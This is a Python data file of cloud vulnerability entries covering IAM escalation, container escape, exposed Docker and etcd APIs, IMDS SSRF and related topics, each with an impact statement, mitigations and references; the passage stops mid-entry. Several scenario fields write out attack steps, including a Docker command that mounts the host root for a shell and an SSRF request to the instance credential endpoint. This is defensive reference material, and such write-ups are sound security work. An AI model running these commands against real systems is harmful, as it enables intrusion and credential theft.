CLOUD_VULNS = [
    {
        "slug": "iam-privilege-escalation",
        "title": "IAM Privilege Escalation",
        "category_slug": "cloud",
        "parent_slug": None,
        "severity": "Critical",
        "platform_tags": ["AWS", "GCP", "Azure", "Cloud"],
        "description": (
            "IAM privilege escalation occurs when a low-privileged cloud identity exploits misconfigured "
            "permissions, overly permissive policies, or indirect privilege paths to obtain elevated access "
            "within a cloud environment. Attackers may abuse permissions such as iam:PassRole, "
            "iam:CreatePolicyVersion, or iam:AttachUserPolicy to grant themselves administrative rights. "
            "Lateral movement via role assumption chains or lambda invocation abuse can compound the risk significantly."
        ),
        "impact": (
            "Successful IAM privilege escalation grants an attacker administrative control over cloud resources, "
            "enabling data exfiltration, resource destruction, or persistent backdoor creation. In shared "
            "tenancy environments this can lead to cross-account compromise. The blast radius can span "
            "an entire AWS organization or GCP project hierarchy."
        ),
        "mitigations": [
            "Apply least-privilege IAM policies; avoid wildcard (*) actions and resources",
            "Regularly audit IAM roles and policies using tools like IAM Access Analyzer and Cloudsplaining",
            "Enable AWS CloudTrail / GCP Audit Logs / Azure Activity Logs and alert on sensitive API calls",
            "Use permission boundaries and service control policies (SCPs) to cap maximum privilege",
            "Implement just-in-time (JIT) access rather than persistent elevated permissions",
        ],
        "cwe_ids": ["CWE-269", "CWE-732"],
        "owasp_refs": [],
        "cve_ids": [],
        "scenario": (
            "A developer has the iam:PassRole and lambda:CreateFunction permissions. An attacker who "
            "compromises the developer's credentials creates a Lambda function with an admin execution role, "
            "invokes it, and escalates to full administrative access."
        ),
        "references": [
            "https://rhinosecuritylabs.com/aws/aws-privilege-escalation-methods-mitigation/",
            "https://docs.aws.amazon.com/IAM/latest/UserGuide/access_policies_boundaries.html",
        ],
        "tags": ["iam", "privilege-escalation", "cloud", "aws", "gcp", "azure"],
    },
    {
        "slug": "exposed-cloud-credentials",
        "title": "Exposed Cloud Credentials",
        "category_slug": "cloud",
        "parent_slug": None,
        "severity": "Critical",
        "platform_tags": ["AWS", "GCP", "Azure", "Cloud"],
        "description": (
            "Cloud credentials — including AWS access keys, GCP service account JSON files, and Azure "
            "client secrets — are frequently leaked through public repositories, container images, CI/CD "
            "pipeline logs, and application source code. Even short-lived exposure allows automated scanners "
            "and threat actors to harvest and exploit these credentials within minutes of publication. "
            "Hardcoded credentials in code or Dockerfiles are a common root cause."
        ),
        "impact": (
            "Leaked cloud credentials can be used to enumerate, exfiltrate, or destroy cloud resources "
            "without triggering standard authentication controls. An attacker with valid AWS access keys "
            "can spin up cryptomining infrastructure, exfiltrate S3 data, or pivot to production systems. "
            "Costs and data breaches from single credential leaks can reach millions of dollars."
        ),
        "mitigations": [
            "Never hardcode credentials; use IAM instance roles, Workload Identity, or Managed Identities instead",
            "Integrate secret scanning tools (GitGuardian, TruffleHog, GitHub Advanced Security) into CI/CD",
            "Rotate and revoke any leaked credentials immediately and investigate for unauthorized usage",
            "Use short-lived credentials via OIDC federation and avoid long-lived static access keys",
            "Enable CloudTrail / GCP Audit Logs and alert on API calls from unexpected regions or IPs",
        ],
        "cwe_ids": ["CWE-312", "CWE-798"],
        "owasp_refs": ["API8:2023"],
        "cve_ids": [],
        "scenario": (
            "A developer accidentally commits a .env file containing AWS_ACCESS_KEY_ID and "
            "AWS_SECRET_ACCESS_KEY to a public GitHub repo. Within 10 minutes a bot harvests the keys "
            "and launches 50 EC2 instances for cryptomining, generating a $30,000 bill."
        ),
        "references": [
            "https://trufflesecurity.com/blog/trufflehog",
            "https://docs.aws.amazon.com/IAM/latest/UserGuide/id_credentials_access-keys.html",
        ],
        "tags": ["credential-exposure", "secrets", "cloud", "aws", "gcp", "azure"],
    },
    {
        "slug": "misconfigured-security-groups",
        "title": "Misconfigured Security Groups / Firewall Rules",
        "category_slug": "cloud",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["AWS", "GCP", "Azure", "Cloud"],
        "description": (
            "Cloud security groups and firewall rules define which network traffic is allowed to reach "
            "compute resources. Misconfigurations such as inbound 0.0.0.0/0 rules on sensitive ports "
            "(22/SSH, 3389/RDP, 5432/PostgreSQL, 27017/MongoDB) expose internal services directly to "
            "the internet. These misconfigurations are often introduced during rapid development, debugging, "
            "or by inexperienced operators who prioritize convenience over security."
        ),
        "impact": (
            "Exposed management ports allow brute-force attacks, exploitation of unpatched services, and "
            "direct unauthorized access. Exposed database ports can result in mass data exfiltration. "
            "In 2017, the MongoDB ransomware wave exploited publicly exposed instances with no "
            "authentication, affecting over 27,000 servers."
        ),
        "mitigations": [
            "Audit security groups regularly with AWS Config rules (e.g., restricted-ssh) or equivalent",
            "Use bastion hosts or VPN/SSM Session Manager instead of opening SSH/RDP to the internet",
            "Apply the principle of least-privilege networking — only open ports that are required",
            "Enable VPC Flow Logs and alert on unexpected inbound connections to sensitive ports",
            "Use infrastructure-as-code (Terraform, CDK) with policy-as-code checks to prevent overly permissive rules",
        ],
        "cwe_ids": ["CWE-923", "CWE-284"],
        "owasp_refs": [],
        "cve_ids": [],
        "scenario": (
            "During a hotfix a developer adds an inbound rule 0.0.0.0/0:5432 to a production RDS "
            "security group to debug from home. The change is forgotten, and three weeks later an "
            "attacker discovers and exfiltrates the customer database."
        ),
        "references": [
            "https://docs.aws.amazon.com/config/latest/developerguide/restricted-ssh.html",
        ],
        "tags": ["cloud", "network", "security-groups", "firewall", "misconfiguration"],
    },
    {
        "slug": "unauthenticated-serverless-function",
        "title": "Unauthenticated Serverless Function Exposure",
        "category_slug": "cloud",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["AWS", "GCP", "Azure", "Cloud"],
        "description": (
            "Serverless functions (AWS Lambda, GCP Cloud Functions, Azure Functions) can be inadvertently "
            "exposed to unauthenticated callers when authorization is set to NONE or when API Gateway "
            "resource policies are overly permissive. These functions often process sensitive business "
            "logic or have access to backend resources such as RDS databases, S3 buckets, or secrets. "
            "The absence of authentication at the function trigger level creates a direct attack surface."
        ),
        "impact": (
            "An unauthenticated attacker can invoke production business logic, trigger financial transactions, "
            "modify database records, or access internal APIs without any credentials. Functions with "
            "elevated IAM execution roles can be abused for privilege escalation or lateral movement "
            "across the cloud account."
        ),
        "mitigations": [
            "Require IAM authentication or API Gateway authorizers (JWT/Cognito/Lambda authorizer) for all functions",
            "Audit Lambda function policies and API Gateway resource policies for public access",
            "Apply function-level resource policies that restrict invocation to specific principals",
            "Use AWS Lambda function URLs with AuthType=AWS_IAM instead of NONE",
            "Implement WAF rules on API Gateway to restrict access by IP or rate-limit unauthenticated endpoints",
        ],
        "cwe_ids": ["CWE-306", "CWE-284"],
        "owasp_refs": ["API2:2023"],
        "cve_ids": [],
        "scenario": (
            "A payment microservice deployed as a Lambda function behind API Gateway has its authorizer "
            "removed during a rollback. The unauthenticated endpoint is discovered by an attacker who "
            "triggers thousands of fraudulent payment initiation requests."
        ),
        "references": [
            "https://docs.aws.amazon.com/lambda/latest/dg/access-control-resource-based.html",
        ],
        "tags": ["serverless", "lambda", "cloud", "authentication", "authorization"],
    },
    {
        "slug": "container-escape",
        "title": "Container Escape",
        "category_slug": "cloud",
        "parent_slug": None,
        "severity": "Critical",
        "platform_tags": ["Docker", "Kubernetes", "Linux", "Cloud"],
        "description": (
            "Container escape vulnerabilities allow a process running inside a container to break out "
            "of its isolation boundary and gain access to the underlying host operating system. Escape "
            "vectors include privileged container mode, dangerous Linux capabilities (CAP_SYS_ADMIN, "
            "CAP_NET_ADMIN), writable host path mounts (/var/run/docker.sock, /etc, /proc), kernel "
            "exploits (runc CVE-2019-5736, Dirty Pipe), and namespace breakout techniques."
        ),
        "impact": (
            "A successful container escape gives the attacker root-level access to the container host, "
            "enabling compromise of all co-located containers, access to cloud instance metadata, and "
            "potential lateral movement across the Kubernetes cluster. In multi-tenant environments "
            "this can lead to full cluster takeover and cross-tenant data exposure."
        ),
        "mitigations": [
            "Never run containers as --privileged; drop all capabilities and add only what is needed",
            "Do not mount the Docker socket (/var/run/docker.sock) into containers",
            "Use read-only root filesystems and seccomp/AppArmor/SELinux profiles",
            "Keep container runtime (Docker, containerd) and kernel patched against known escapes",
            "Use gVisor or Kata Containers for additional isolation in multi-tenant environments",
        ],
        "cwe_ids": ["CWE-250", "CWE-269"],
        "owasp_refs": [],
        "cve_ids": ["CVE-2019-5736", "CVE-2022-0847"],
        "scenario": (
            "A web application container runs with --privileged. An attacker exploiting an RCE in the "
            "web app writes a cgroup release_agent payload that executes on the host, obtaining a root "
            "shell outside the container."
        ),
        "references": [
            "https://book.hacktricks.xyz/linux-hardening/privilege-escalation/docker-security/docker-breakout-privilege-escalation",
            "https://nvd.nist.gov/vuln/detail/CVE-2019-5736",
        ],
        "tags": ["container", "docker", "kubernetes", "escape", "privilege-escalation"],
    },
    {
        "slug": "docker-api-exposure",
        "title": "Exposed Docker API",
        "category_slug": "cloud",
        "parent_slug": None,
        "severity": "Critical",
        "platform_tags": ["Docker", "Linux", "Cloud"],
        "description": (
            "The Docker daemon exposes a REST API that allows full control over container lifecycle, "
            "image management, and host filesystem access via volume mounts. When the Docker API is "
            "bound to a TCP port (e.g., 0.0.0.0:2375) without TLS or authentication, any network-accessible "
            "client can create privileged containers, mount the host filesystem, and execute arbitrary "
            "commands as root on the underlying host. Shodan regularly indexes thousands of exposed Docker daemons."
        ),
        "impact": (
            "An attacker with access to the Docker API can immediately achieve root code execution on the "
            "host by mounting /etc/cron.d or /root/.ssh from a container. All data on the host and in "
            "other containers is compromised. The host can be enrolled into a botnet or used as a "
            "pivot point for further cloud account compromise."
        ),
        "mitigations": [
            "Bind the Docker daemon to a Unix socket (/var/run/docker.sock) rather than a TCP port",
            "If TCP is required, enforce mutual TLS (--tlsverify) with client certificates",
            "Restrict access to the Docker socket to only trusted processes and users",
            "Use firewall rules to block external access to port 2375/2376",
            "Monitor Shodan/Censys exposure and enable Docker audit logging",
        ],
        "cwe_ids": ["CWE-306", "CWE-284"],
        "owasp_refs": [],
        "cve_ids": [],
        "scenario": (
            "A developer enables Docker's TCP listener (tcp://0.0.0.0:2375) to allow remote management "
            "but forgets to restrict access. An attacker discovers it via Shodan, runs "
            "`docker -H tcp://target:2375 run -v /:/host ubuntu chroot /host bash`, and owns the server."
        ),
        "references": [
            "https://docs.docker.com/engine/security/protect-access/",
        ],
        "tags": ["docker", "api", "exposure", "cloud", "container"],
    },
    {
        "slug": "kubernetes-rbac-misconfiguration",
        "title": "Kubernetes RBAC Misconfiguration",
        "category_slug": "cloud",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["Kubernetes", "Cloud"],
        "description": (
            "Kubernetes Role-Based Access Control (RBAC) misconfiguration encompasses overly permissive "
            "ClusterRoleBindings, wildcard verb/resource grants, and misuse of cluster-admin for "
            "service accounts. Common patterns include binding all service accounts to cluster-admin, "
            "granting pods the ability to create other pods or exec into them, and using the "
            "system:authenticated group in ClusterRoleBindings. These mistakes compound with other "
            "vulnerabilities to enable rapid cluster takeover."
        ),
        "impact": (
            "An attacker who compromises a pod with overly permissive RBAC can create new privileged "
            "pods, read all secrets (including other service account tokens), delete workloads, or "
            "deploy malicious DaemonSets across all nodes. Cluster-admin compromise results in complete "
            "cluster takeover and potential cloud account compromise via node IAM roles."
        ),
        "mitigations": [
            "Audit RBAC permissions regularly using tools like kubectl-who-can, rbac-lookup, or Polaris",
            "Never bind cluster-admin to service accounts used by applications",
            "Use namespace-scoped Roles instead of ClusterRoles wherever possible",
            "Apply Pod Security Admission to prevent privileged pods from running",
            "Enable Kubernetes audit logging and alert on sensitive API calls (secrets, exec, bind)",
        ],
        "cwe_ids": ["CWE-269", "CWE-732"],
        "owasp_refs": [],
        "cve_ids": [],
        "scenario": (
            "A Helm chart for a monitoring tool binds its service account to cluster-admin for simplicity. "
            "An attacker who exploits an RCE in the monitoring app uses the service account token to "
            "list all secrets and extract database passwords and cloud credentials from every namespace."
        ),
        "references": [
            "https://kubernetes.io/docs/reference/access-authn-authz/rbac/",
            "https://blog.aquasec.com/kubernetes-rbac",
        ],
        "tags": ["kubernetes", "rbac", "cloud", "privilege-escalation", "misconfiguration"],
    },
    {
        "slug": "kubernetes-etcd-exposure",
        "title": "Exposed etcd without Authentication",
        "category_slug": "cloud",
        "parent_slug": None,
        "severity": "Critical",
        "platform_tags": ["Kubernetes", "Cloud"],
        "description": (
            "etcd is the distributed key-value store used by Kubernetes to persist all cluster state, "
            "including secrets, service account tokens, and configuration. When etcd is exposed on its "
            "default port (2379/2380) without peer authentication or client certificate verification, "
            "any network-accessible client can read and write arbitrary cluster state. Self-managed "
            "Kubernetes clusters and certain managed services with misconfigured network policies are "
            "vulnerable."
        ),
        "impact": (
            "Unauthenticated access to etcd allows an attacker to extract all Kubernetes secrets "
            "(including TLS certificates and service account tokens), modify cluster configuration, "
            "and inject malicious pods or ClusterRoleBindings. This is equivalent to full cluster "
            "compromise and is often leveraged in Kubernetes CVEs and red team engagements."
        ),
        "mitigations": [
            "Enable peer and client certificate authentication for etcd (--client-cert-auth, --peer-client-cert-auth)",
            "Restrict etcd port access to only the Kubernetes API server via network policy or firewall rules",
            "Encrypt etcd at rest using KMS provider integration",
            "Regularly rotate etcd peer and client certificates",
            "Monitor etcd for unexpected read/write operations",
        ],
        "cwe_ids": ["CWE-306", "CWE-312"],
        "owasp_refs": [],
        "cve_ids": [],
        "scenario": (
            "A self-hosted Kubernetes control plane binds etcd on 0.0.0.0:2379 without client auth. "
            "An attacker on the same network uses etcdctl to dump all keys, extracting the cluster's "
            "CA certificate and all service account tokens in plain text."
        ),
        "references": [
            "https://etcd.io/docs/v3.5/op-guide/security/",
        ],
        "tags": ["kubernetes", "etcd", "cloud", "authentication", "secrets"],
    },
    {
        "slug": "secrets-in-env-vars",
        "title": "Secrets Stored in Environment Variables",
        "category_slug": "cloud",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["AWS", "GCP", "Azure", "Kubernetes", "Docker", "Cloud"],
        "description": (
            "Storing secrets such as database passwords, API keys, and private keys as environment "
            "variables in container definitions, Kubernetes manifests, CI/CD pipelines, or Lambda "
            "configuration is a common but insecure practice. These values are often visible in cloud "
            "console UIs, included in container image layers, exposed in crash dumps, and logged by "
            "monitoring agents. Kubernetes Secrets stored as base64-encoded values in etcd without "
            "envelope encryption are also effectively plaintext."
        ),
        "impact": (
            "Secrets in environment variables can be harvested by any process with read access to "
            "/proc/*/environ on Linux, by CloudWatch log subscriptions that capture environment dumps, "
            "or by SSRF attacks targeting the AWS metadata endpoint. Compromise of these secrets "
            "typically leads to database breaches, third-party API abuse, or cloud account takeover."
        ),
        "mitigations": [
            "Use dedicated secrets management solutions: AWS Secrets Manager, GCP Secret Manager, HashiCorp Vault",
            "Mount secrets as files rather than environment variables in Kubernetes pods",
            "Enable envelope encryption for Kubernetes Secrets using a KMS provider",
            "Rotate secrets regularly and use short-lived credentials where possible",
            "Scan IaC (Terraform, Helm) and CI/CD configs for hardcoded secrets before merging",
        ],
        "cwe_ids": ["CWE-312", "CWE-314"],
        "owasp_refs": [],
        "cve_ids": [],
        "scenario": (
            "A Kubernetes Deployment manifest checked into git contains DATABASE_PASSWORD as a plaintext "
            "env var. A new contractor with repo read access harvests the credentials and exfiltrates "
            "customer PII from the production database."
        ),
        "references": [
            "https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html",
        ],
        "tags": ["secrets", "environment-variables", "kubernetes", "cloud", "misconfiguration"],
    },
    {
        "slug": "imds-ssrf",
        "title": "Cloud Metadata Service (IMDS) SSRF",
        "category_slug": "cloud",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["AWS", "GCP", "Azure", "Cloud"],
        "description": (
            "The Instance Metadata Service (IMDS) available at 169.254.169.254 on cloud VMs provides "
            "instance-level metadata including temporary IAM credentials, instance identity documents, "
            "and user-data scripts. When a web application hosted on a cloud VM is vulnerable to SSRF, "
            "attackers can pivot to the IMDS endpoint to steal the attached IAM role credentials. "
            "IMDSv1 is particularly dangerous as it requires no authentication and supports non-GET methods."
        ),
        "impact": (
            "SSRF-via-IMDS allows an attacker to retrieve temporary AWS/GCP/Azure credentials scoped "
            "to the EC2/GCE instance's IAM role. These credentials can be used externally to perform "
            "all actions the role permits, including S3 data exfiltration, EC2 API manipulation, and "
            "lateral movement. The Capital One breach (2019) exploited this vector."
        ),
        "mitigations": [
            "Enforce IMDSv2 (token-based) on all EC2 instances; IMDSv2 requires a PUT request before metadata retrieval",
            "Restrict metadata service access via iptables to only specific processes",
            "Scope instance IAM roles to the minimum permissions required",
            "Implement SSRF protections: allowlists, blocking 169.254.169.254 in egress rules",
            "Use GCP's metadata concealment and Azure's IMDS access controls",
        ],
        "cwe_ids": ["CWE-918"],
        "owasp_refs": ["A10:2021"],
        "cve_ids": [],
        "scenario": (
            "An AWS EC2 instance running a web app with an SSRF vulnerability is configured with "
            "IMDSv1 and an admin IAM role. An attacker sends: "
            "GET /fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/AdminRole "
            "and receives temporary credentials with full EC2 and S3 access."
        ),
        "references": [
            "https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html",
            "https://krebsonsecurity.com/2019/08/what-we-can-learn-from-the-capital-one-hack/",
        ],
        "tags": ["ssrf", "imds", "cloud", "aws", "gcp", "azure", "credential-theft"],
    },
    {
        "slug": "s3-bucket-misconfiguration",
        "title": "S3 Bucket Public Access Misconfiguration",
        "category_slug": "cloud",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["AWS", "Cloud"],
        "description": (
            "Amazon S3 buckets can be inadvertently made publicly accessible through misconfigured bucket "
            "policies, ACLs, or by disabling the S3 Block Public Access feature. Publicly readable buckets "
            "expose internal documents, PII, credentials, and application backups. Publicly writable "
            "buckets allow malicious file uploads and hosting of phishing content or malware. "
            "Automated scanners continuously enumerate exposed buckets using common naming patterns."
        ),
        "impact": (
            "Public S3 buckets have been responsible for some of the largest data breaches in cloud history, "
            "exposing millions of records from companies like Capital One, Twitch, and GoDaddy. "
            "Exposed buckets may contain database backups, environment files, customer data, or "
            "cryptographic keys. Publicly writable buckets can be used for malware distribution or "
            "to tamper with application assets."
        ),
        "mitigations": [
            "Enable S3 Block Public Access at both the account and bucket level",
            "Use AWS Config rule s3-bucket-public-read-prohibited to detect misconfigurations",
            "Apply bucket policies that explicitly deny s3:GetObject to the * principal unless required",
            "Enable S3 server access logging and CloudTrail data events to detect unauthorized access",
            "Use Amazon Macie to automatically discover and classify sensitive data in S3",
        ],
        "cwe_ids": ["CWE-284", "CWE-732"],
        "owasp_refs": [],
        "cve_ids": [],
        "scenario": (
            "A developer creates an S3 bucket named 'company-user-uploads-prod' and sets it to public-read "
            "to simplify content delivery. The bucket contains unredacted KYC documents with passport "
            "scans and SSNs for 400,000 customers, discovered by a researcher using bucket enumeration tools."
        ),
        "references": [
            "https://docs.aws.amazon.com/AmazonS3/latest/userguide/access-control-block-public-access.html",
        ],
        "tags": ["s3", "aws", "cloud", "misconfiguration", "data-exposure"],
    },
    {
        "slug": "azure-managed-identity-abuse",
        "title": "Azure Managed Identity Abuse",
        "category_slug": "cloud",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["Azure", "Cloud"],
        "description": (
            "Azure Managed Identities provide Azure resources with an automatically managed identity in "
            "Azure Active Directory, eliminating the need to store credentials. However, if an attacker "
            "achieves code execution on a VM, container, or function with a managed identity assigned, "
            "they can request access tokens from the Azure IMDS endpoint (169.254.169.254) and use "
            "them to call Azure Resource Manager, Microsoft Graph, Key Vault, or other Azure services. "
            "Overly permissive managed identity role assignments amplify the impact significantly."
        ),
        "impact": (
            "An attacker with code execution context can silently obtain OAuth2 bearer tokens for Azure "
            "services and perform actions scoped to the assigned roles. With Contributor or Owner roles, "
            "this leads to full subscription compromise, data exfiltration from Azure Storage, key "
            "extraction from Key Vault, and creation of new backdoor service principals."
        ),
        "mitigations": [
            "Assign the minimum required RBAC roles to managed identities; avoid Contributor/Owner at subscription scope",
            "Audit managed identity role assignments using Azure Policy and Access Reviews",
            "Use conditional access policies to restrict token usage by IP or managed device",
            "Monitor IMDS token requests and Azure AD sign-in logs for anomalous managed identity activity",
            "Prefer user-assigned managed identities with defined lifecycle over system-assigned ones",
        ],
        "cwe_ids": ["CWE-269", "CWE-306"],
        "owasp_refs": [],
        "cve_ids": [],
        "scenario": (
            "An Azure VM running a vulnerable web application has a system-assigned managed identity "
            "with Contributor access to the subscription. An attacker exploiting RCE queries "
            "http://169.254.169.254/metadata/identity/oauth2/token and uses the token to enumerate "
            "and delete all resources in the subscription."
        ),
        "references": [
            "https://docs.microsoft.com/en-us/azure/active-directory/managed-identities-azure-resources/overview",
        ],
        "tags": ["azure", "managed-identity", "cloud", "privilege-escalation", "oauth"],
    },
    {
        "slug": "gcp-service-account-key-abuse",
        "title": "GCP Service Account Key Abuse",
        "category_slug": "cloud",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["GCP", "Cloud"],
        "description": (
            "GCP service account keys are long-lived JSON credentials that authenticate as a service "
            "account without time-based expiry. Developers frequently download these keys for local "
            "development and then commit them to version control, embed them in container images, "
            "or share them insecurely. Unlike GCP Workload Identity, service account keys do not "
            "support automatic rotation and can remain valid for years if not explicitly revoked."
        ),
        "impact": (
            "A leaked service account key grants persistent access to all GCP resources the service "
            "account can access. With Editor or Owner bindings, attackers can access GCS buckets, "
            "Cloud SQL databases, Pub/Sub topics, and Cloud Functions. Keys found in public Docker "
            "Hub images have been exploited within hours of publication."
        ),
        "mitigations": [
            "Use GCP Workload Identity Federation instead of service account key files for production workloads",
            "Enforce organization policy constraints/iam.disableServiceAccountKeyCreation",
            "Scan Docker images and repositories for service account JSON files using automated tooling",
            "Set key expiry policies and audit unused keys via IAM Recommender",
            "Alert on service account key usage from unexpected IPs or regions via Cloud Audit Logs",
        ],
        "cwe_ids": ["CWE-312", "CWE-798"],
        "owasp_refs": [],
        "cve_ids": [],
        "scenario": (
            "A data engineer's service account key with BigQuery Admin access is committed to a private "
            "GitHub repo that is later made public during a restructuring. A threat actor discovers the "
            "key and exfiltrates 2TB of customer analytics data from BigQuery."
        ),
        "references": [
            "https://cloud.google.com/iam/docs/best-practices-service-accounts",
        ],
        "tags": ["gcp", "service-account", "cloud", "credential-exposure", "keys"],
    },
    {
        "slug": "terraform-state-exposure",
        "title": "Exposed Terraform State File",
        "category_slug": "cloud",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["AWS", "GCP", "Azure", "Cloud"],
        "description": (
            "Terraform state files (terraform.tfstate) contain a complete snapshot of all managed "
            "infrastructure, including resource configurations, IDs, and critically — sensitive values "
            "such as database passwords, access keys, and private keys stored in plaintext. "
            "When state files are stored in public S3 buckets, committed to version control, or "
            "left on developer workstations without encryption, they become high-value targets for "
            "infrastructure reconnaissance and credential harvesting."
        ),
        "impact": (
            "An exposed state file allows an attacker to fully enumerate the target's cloud infrastructure, "
            "extract credentials and secrets stored as outputs or resource attributes, and use that "
            "information to compromise cloud accounts, databases, and third-party integrations. "
            "It effectively provides a complete attacker map of the target environment."
        ),
        "mitigations": [
            "Store remote state in encrypted backends (S3 + KMS, Terraform Cloud) with strict IAM access",
            "Add terraform.tfstate and *.tfstate.backup to .gitignore across all repositories",
            "Enable S3 bucket versioning and access logging for state storage buckets",
            "Mark sensitive outputs with sensitive = true to prevent them appearing in CLI output",
            "Use Vault or AWS Secrets Manager for secrets instead of storing them as Terraform resources",
        ],
        "cwe_ids": ["CWE-312", "CWE-284"],
        "owasp_refs": [],
        "cve_ids": [],
        "scenario": (
            "A startup stores Terraform state in an S3 bucket without Block Public Access. A researcher "
            "discovers the bucket, downloads the state file, and finds RDS passwords, Stripe API keys, "
            "and GitHub personal access tokens in plaintext within the resource attributes."
        ),
        "references": [
            "https://developer.hashicorp.com/terraform/language/state/sensitive-data",
        ],
        "tags": ["terraform", "iac", "cloud", "state", "secrets", "misconfiguration"],
    },
    {
        "slug": "ecr-public-image-exposure",
        "title": "Sensitive Data in Public Container Images",
        "category_slug": "cloud",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["Docker", "AWS", "Cloud"],
        "description": (
            "Container images pushed to public registries (Docker Hub, ECR Public, GHCR) may inadvertently "
            "contain sensitive data baked into image layers. This includes environment files, service "
            "account key files, SSH private keys, and application secrets copied during build. "
            "Even if the file is deleted in a subsequent layer, it remains accessible in the prior "
            "layer's filesystem via docker history or layer extraction tools."
        ),
        "impact": (
            "Attackers routinely scrape public container registries for sensitive data using automated "
            "tools. Credentials found in image layers can be immediately used to compromise cloud "
            "accounts, databases, and third-party services. The immutable nature of image layers means "
            "that once pushed, the data is difficult to fully retract even after the image is deleted."
        ),
        "mitigations": [
            "Use multi-stage builds to prevent secrets from appearing in final image layers",
            "Use Docker BuildKit secrets (--secret) for build-time credentials instead of ARGs or ENV",
            "Scan images with Trivy, Grype, or Snyk Container before pushing to any registry",
            "Never add .env files, credentials, or key files via COPY/ADD in Dockerfiles",
            "Audit existing public images with tools like docker-image-extract and Dockle",
        ],
        "cwe_ids": ["CWE-312", "CWE-527"],
        "owasp_refs": [],
        "cve_ids": [],
        "scenario": (
            "A developer copies a .env file into a Docker image during build for convenience, then removes it "
            "in a later layer. The image is pushed to Docker Hub as public. An attacker extracts "
            "the earlier layer and finds production database credentials and Stripe secret keys."
        ),
        "references": [
            "https://docs.docker.com/build/building/secrets/",
        ],
        "tags": ["docker", "container", "registry", "secrets", "cloud"],
    },
    {
        "slug": "kubernetes-dashboard-exposure",
        "title": "Exposed Kubernetes Dashboard",
        "category_slug": "cloud",
        "parent_slug": None,
        "severity": "Critical",
        "platform_tags": ["Kubernetes", "Cloud"],
        "description": (
            "The Kubernetes Dashboard is a web-based UI for cluster management. When exposed externally "
            "via LoadBalancer or NodePort without authentication, or when deployed with a service account "
            "that has cluster-admin privileges, it becomes a critical attack surface. Historically, "
            "default deployments did not require authentication tokens, and many tutorial configurations "
            "intentionally disable auth to simplify access — creating production misconfigurations."
        ),
        "impact": (
            "An unauthenticated attacker with access to the Kubernetes Dashboard can deploy malicious "
            "containers, view and extract all Kubernetes Secrets, modify deployments, and execute "
            "commands inside running pods. The Tesla Kubernetes cryptojacking incident (2018) exploited "
            "an exposed Dashboard to mine cryptocurrency using Tesla's cloud infrastructure."
        ),
        "mitigations": [
            "Never expose the Kubernetes Dashboard via external LoadBalancer; use kubectl port-forward only",
            "Require authentication tokens and enforce RBAC for Dashboard access",
            "Deploy Dashboard with a read-only service account bound to a minimal ClusterRole",
            "Use Kubernetes audit logs to detect Dashboard API calls from unexpected sources",
            "Consider replacing the Dashboard with more secure alternatives like Lens or Headlamp",
        ],
        "cwe_ids": ["CWE-306", "CWE-284"],
        "owasp_refs": [],
        "cve_ids": [],
        "scenario": (
            "A Kubernetes cluster's dashboard is exposed via a public LoadBalancer with skip-login enabled. "
            "An attacker discovers it via Shodan, deploys a DaemonSet running XMRig on all nodes, "
            "and mines Monero for three weeks before the unusual cloud bill triggers an investigation."
        ),
        "references": [
            "https://kubernetes.io/docs/tasks/access-application-cluster/web-ui-dashboard/",
            "https://redlock.io/blog/cryptojacking-tesla",
        ],
        "tags": ["kubernetes", "dashboard", "cloud", "exposure", "authentication"],
    },
    {
        "slug": "cloud-storage-ransomware",
        "title": "Cloud Storage Ransomware via Object Versioning Abuse",
        "category_slug": "cloud",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["AWS", "GCP", "Azure", "Cloud"],
        "description": (
            "Cloud storage ransomware attacks target S3, GCS, and Azure Blob Storage by using valid "
            "credentials to delete object versions or lifecycle policies that protect against data loss. "
            "An attacker with s3:DeleteObjectVersion permissions can permanently destroy all versions "
            "of an object, effectively encrypting or destroying data without deploying ransomware "
            "binaries. Overly permissive IAM policies that include Delete actions make this trivial."
        ),
        "impact": (
            "Data destruction via cloud storage API calls bypasses endpoint detection tools and leaves "
            "minimal forensic artifacts. Organizations without separate backup strategies may permanently "
            "lose critical data. The attack can be executed in minutes and affect petabytes of data "
            "across hundreds of buckets using automated scripts."
        ),
        "mitigations": [
            "Enable S3 Object Lock (WORM) for critical data to prevent deletion during the lock period",
            "Restrict s3:DeleteObject and s3:DeleteObjectVersion to a break-glass IAM role only",
            "Enable MFA delete on S3 buckets to require a second factor for permanent deletions",
            "Replicate critical data to a separate AWS account with independent access controls",
            "Monitor for mass delete API calls via CloudTrail and alert with sub-minute response time",
        ],
        "cwe_ids": ["CWE-284", "CWE-732"],
        "owasp_refs": [],
        "cve_ids": [],
        "scenario": (
            "An attacker obtains leaked AWS credentials with s3:* permissions. They write a script that "
            "enumerates all buckets, disables versioning, then deletes all objects. The company loses "
            "all customer-uploaded files and demands a ransom is left in an S3 object note."
        ),
        "references": [
            "https://www.bleepingcomputer.com/news/security/thousands-of-aws-accounts-hit-by-novel-ransomware-attacks/",
        ],
        "tags": ["cloud", "s3", "ransomware", "data-destruction", "aws"],
    },
    {
        "slug": "ci-cd-pipeline-injection",
        "title": "CI/CD Pipeline Injection",
        "category_slug": "cloud",
        "parent_slug": None,
        "severity": "Critical",
        "platform_tags": ["GitHub Actions", "GitLab CI", "Jenkins", "Cloud"],
        "description": (
            "CI/CD pipeline injection attacks occur when attacker-controlled input — such as pull request "
            "titles, branch names, commit messages, or issue content — is interpolated into pipeline "
            "configuration without sanitization. In GitHub Actions, ${{ github.event.pull_request.title }} "
            "used directly in run: steps creates a command injection vector. Jenkins pipelines that "
            "include user-controlled values in sh or bat steps are similarly vulnerable."
        ),
        "impact": (
            "Successful pipeline injection gives the attacker code execution in the CI/CD environment, "
            "where build systems typically have access to production deployment credentials, signing "
            "keys, cloud IAM roles, and npm/PyPI publishing tokens. A compromised pipeline can inject "
            "malicious code into software artifacts shipped to customers — a supply chain attack."
